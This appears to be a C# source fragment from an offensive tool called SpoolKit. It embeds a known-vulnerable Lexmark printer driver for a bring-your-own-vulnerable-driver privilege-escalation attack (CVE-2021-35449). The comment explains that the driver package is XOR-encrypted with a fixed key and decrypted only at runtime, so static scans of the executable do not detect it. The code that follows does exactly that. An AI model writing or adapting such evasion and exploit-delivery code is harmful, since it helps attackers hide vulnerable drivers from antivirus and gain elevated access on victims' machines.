// Embedded BYOVD driver (Lexmark Universal v2 / ACIDDAMAGE / CVE-2021-35449).
// The CAB is XOR-encrypted at build time (payload_build.encrypt_cab, key 0x7E) and
// embedded as an assembly resource (compiled with: mcs -resource:LMUD1o40.cab.enc,LexmarkCab.cab ...).
// The getter decrypts it, so the known-vulnerable driver content is not visible
// to static scans of SpoolKit.exe.
static class Drivers
{
    const byte Key = 0x7E;

    public static byte[] LexmarkCab
    {
        get
        {
            try
            {
                using (var s = System.Reflection.Assembly.GetExecutingAssembly().GetManifestResourceStream("LexmarkCab.cab"))
                {
                    if (s == null) return null;
                    var ms = new System.IO.MemoryStream();
                    s.CopyTo(ms);
                    var b = ms.ToArray();
                    for (int i = 0; i < b.Length; i++) b[i] ^= Key;
                    return b;
                }
            }
            catch { return null; }
        }
    }
}
